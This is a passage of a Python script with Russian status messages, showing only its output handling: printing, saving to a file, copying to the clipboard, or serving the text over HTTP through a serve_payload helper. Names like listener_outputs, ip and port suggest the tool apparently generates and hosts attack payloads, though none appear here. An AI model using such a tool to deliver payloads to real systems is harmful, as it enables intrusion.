        text_out = format_results(items, rendered, listener_outputs, data, category, palette)

    save_text = text_plain if args.json else raw_text
    return finish_output(args, text_plain, text_out, ip, port, save_text=save_text)


def finish_output(args, text_plain, text_out, ip, port, save_text=None):
    payload_text = save_text if save_text is not None else text_plain

    if args.serve is not None:
        sys.stdout.write(text_out)
        sys.stdout.flush()
        print(f'\nHTTP-сервер: http://{args.serve_host}:{args.serve}/ (или http://{ip}:{args.serve}/) — Ctrl+C для остановки', file=sys.stderr)
        serve_payload(payload_text, args.serve_host, args.serve)
        return 0

    if args.output:
        Path(args.output).write_text(payload_text, encoding='utf-8')
        print(f'Сохранено в {args.output}', file=sys.stderr)

    if args.copy:
        ok, msg = copy_to_clipboard(payload_text.rstrip('\n'))
        print(msg, file=sys.stderr)

    if not (args.output or args.copy):
        sys.stdout.write(text_out)
    return 0


if __name__ == '__main__':
    sys.exit(main())
